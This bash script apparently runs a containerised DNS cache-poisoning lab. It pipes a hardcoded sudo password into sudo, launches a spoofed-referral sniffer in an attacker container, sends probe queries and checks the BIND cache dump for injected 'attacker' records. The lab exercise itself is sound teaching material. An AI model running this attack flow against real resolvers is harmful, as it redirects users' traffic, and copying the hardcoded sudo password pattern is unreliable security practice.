#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
c seed-attacker pkill -f spoof_ 2>/dev/null
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
c local-dns-server-10.9.0.53 rndc flush
printf 'dees\n' | $D docker exec -d seed-attacker python3 -u /volumes/spoof_referral.py $IFACE
echo "waiting for sniffer to be ready..."
sleep 9
c seed-attacker pgrep -af spoof_referral
for n in ab1cd ef2gh ij3kl mn4op; do
  echo "--- $n"
  c user-10.9.0.5 dig $n.example.com +short
  sleep 1
done
c local-dns-server-10.9.0.53 rndc dumpdb -cache
echo "--- attacker hits"
c local-dns-server-10.9.0.53 grep -c attacker /var/cache/bind/dump.db
c local-dns-server-10.9.0.53 grep -n attacker /var/cache/bind/dump.db | head -4
echo "--- mail.example.com"
c user-10.9.0.5 dig mail.example.com +short
c seed-attacker pkill -f spoof_ 2>/dev/null
echo "=== DONE"